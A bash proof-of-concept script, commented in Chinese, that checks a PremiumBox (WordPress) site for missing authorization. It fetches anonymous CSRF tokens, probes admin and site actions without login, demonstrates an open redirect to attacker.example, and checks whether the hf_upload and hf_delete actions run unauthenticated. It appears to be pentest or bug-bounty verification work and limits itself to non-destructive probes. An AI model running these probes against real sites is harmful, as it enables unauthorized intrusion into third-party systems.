#!/usr/bin/env bash
# PremiumBox 双分发器鉴权盘点 + hf_upload/hf_delete 零凭据入逻辑判据
# 用法: H=https://<target> bash premiumbox_dispatcher_caps_inventory.sh
# 只读语义：仅匿名会话 + 空体/无害参数 POST；不上传真实文件、不删任何东西（id 用不存在的 1）
set -u
H="${H:?set H=https://<target>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
C=(--noproxy '*' -sk -m 25 -A "$UA")     # 必须直连：平台 mitm 代理对 premiumbox 站点常恒 502 / 改写响应
TMP="$(mktemp -d)"; cd "$TMP" || exit 1
: > login.html                            # 预建，避免 000（连不上）时 grep 报错盖住真判据

echo '=== [0] 匿名取同会话 CSRF 对（yid 12 位 hex + ynd） ==='
curl "${C[@]}" -c cj.txt -o login.html -w 'GET /login/  %{http_code} %{size_download}B\n' "$H/login/"
YID=$(grep -oE 'yid=[0-9a-f]{12}' login.html 2>/dev/null | head -1 | cut -d= -f2)
YND=$(grep -oE 'ynd=[0-9]+'      login.html 2>/dev/null | head -1 | cut -d= -f2)
echo "  yid=$YID  ynd=$YND"
if [ -z "$YID" ]; then
  echo '=> 未取到 yid：三种可能 —— ① 目标不是 premiumbox；'
  echo '   ② /login/ 模板不同（改看 / 或 /account/ 页是否内嵌 yid）；'
  echo '   ③ 请求根本没通（000 = 出口/代理问题，先 curl -v 单发确认）。停止。'
  exit 1
fi
# 注意：yid = mb_substr(md5(AUTH_SALT+session_id()+NONCE_SALT),0,12)，随会话变，必须与 Cookie 罐同会话

ACT() { echo "$H/premium_admin_action-$1.html?meth=post&yid=$YID&ynd=$YND"; }
SIT() { echo "$H/premium_site_action-$1.html?meth=post&yid=$YID&ynd=$YND&lang=ru"; }

# probe <url> <label> [post_data] -> 状态码 / 字节数 / body md5 前 10 位 / 首 60 字节摘要
probe() {
  local url="$1" label="$2" data="${3:-}" out code
  out="$TMP/b.$$"
  : > "$out"
  code=$(curl "${C[@]}" -b cj.txt -o "$out" -w '%{http_code}' -X POST --data "$data" "$url")
  printf '  %-26s %s %6sB md5=%s  %s\n' "$label" "$code" "$(wc -c <"$out")" \
    "$(md5sum <"$out" | cut -c1-10)" "$(head -c 60 "$out" | tr -d '\r\n')"
}

echo
echo '=== [1] 阴性基线：16 个 pn_only_caps 顶层 action，空体 POST 应逐字节同一（435B / md5=2fd18e2f84） ==='
for a in pn_currency all_emlogs pn_parser_logs all_noticeheader pn_maintrance_list \
         pn_schedule_operators all_usve all_advantages all_partners all_blacklist \
         all_geoip_blacklist all_geoip_whitelist pn_psys all_reviews pn_cf finstats_form; do
  probe "$(ACT "$a")" "$a" ''
done
# 判读：全部 200/435B/md5=2fd18e2f84 ⇒ 这一批 caps 门有效（这批全绿才说明判据口径对）
#      任一行偏离 ⇒ 该 action 是例外候选，往下单独看

echo
echo '=== [2] 注册性 / CSRF 判据：随机名 vs 已注册名 ==='
probe "$H/premium_admin_action-zzq$(date +%s)rnd.html?meth=post&yid=$YID&ynd=$YND" 'random action' ''
curl "${C[@]}" -b cj.txt -D - -o /dev/null "$H/premium_admin_action-pn_preferals.html?meth=get&yid=$YID&ynd=$YND" \
  | grep -iE '^(HTTP/|allow:)' || echo '  (无响应)'
# 判读：501/0B = 未注册；405 + Allow: POST = 已注册且 CSRF 过；
#       501/441B 或 103B(anticsfr) = 会话/CSRF 未过 —— 先修 yid，不要当成"未注册"

echo
echo '=== [3] 例外 action：all_users 空体 POST → 302（三分支全跳过，跑到函数末尾 wp_redirect） ==='
curl "${C[@]}" -b cj.txt -D - -o /dev/null -X POST --data '' "$(ACT all_users)" \
  | grep -iE '^(HTTP/|location:|x-redirect-by:)' || echo '  (无响应)'
# 期望：HTTP/2 302 + location: ?paged=0 + x-redirect-by: WordPress

echo
echo '=== [4] 证明真跑完整函数（不是提前 return）：paged 原样回显 ==='
curl "${C[@]}" -b cj.txt -D - -o /dev/null -X POST --data 'paged=7' "$(ACT all_users)" \
  | grep -iE '^(HTTP/|location:)' || echo '  (无响应)'
# 期望：location: ?paged=7

echo
echo '=== [5] 同一缺口的第二个可利用面：_wp_http_referer 零白名单外跳 ==='
echo '    （机制/源码位置见 kb: premiumbox-admin-dispatcher-pn-preferals-open-redirect）'
curl "${C[@]}" -b cj.txt -D - -o /dev/null -X POST \
     --data-urlencode '_wp_http_referer=//attacker.example/x' "$(ACT all_users)" \
  | grep -iE '^(HTTP/|location:|x-redirect-by:)' || echo '  (无响应)'
# 期望：302 + location: attacker.example/x?paged=0（Location 首段即外域主机）

echo
echo '=== [6] 站点分发器：hf_upload / hf_delete 是否被鉴权层拦住 ==='
probe "$(SIT hf_upload)" 'hf_upload' 'formid=upload_hf_form&type=bank&id=1&redir='
probe "$(SIT hf_delete)" 'hf_delete' 'id=1'
# 真 multipart 复测（想确认带文件也进逻辑时再加）：
#   printf '\x89PNG...MARK' > probe.png
#   curl "${C[@]}" -b cj.txt -F 'formid=upload_hf_form' -F 'type=bank' -F 'id=1' \
#        -F 'redir=' -F 'file=@probe.png' "$(SIT hf_upload)"
echo '  阳性对照组（同一 site 分发器下需要登录的 action）：'
probe "$(SIT info_userwallets)" 'ctrl info_userwallets' 'id=1&redir='
probe "$(SIT accountverify)"    'ctrl accountverify'    'id=1&redir='
# 判读：ctrl 应回「Ошибка! Вы должны пройти авторизацию」；
#       hf_upload 200/60B 空 JSON、hf_delete「Ошибка! Файл не существует」
#       都没有鉴权拒绝文案 ⇒ 已进业务分支

echo
echo '=== 判据汇总 ==='
echo '  能力门缺失成立：302 且 Location 带客户端参数；或业务响应无任何鉴权拒绝文案'
echo '  已修复：302 被改写回站内，或出现 435B「Недостаточно прав」'
echo '  103B anticsfr = yid 与 Cookie 不同会话（必须同一 -c/-b 罐、yid 现取）'
echo '  501/0B = action 未注册；441B = 注册但 CSRF 挂'
echo '  红线：本条只主张「非预期进入业务逻辑」；未证明文件落地/可访问/可跨用户删除，'
echo '        不得据此报 file-upload 或任意文件删除'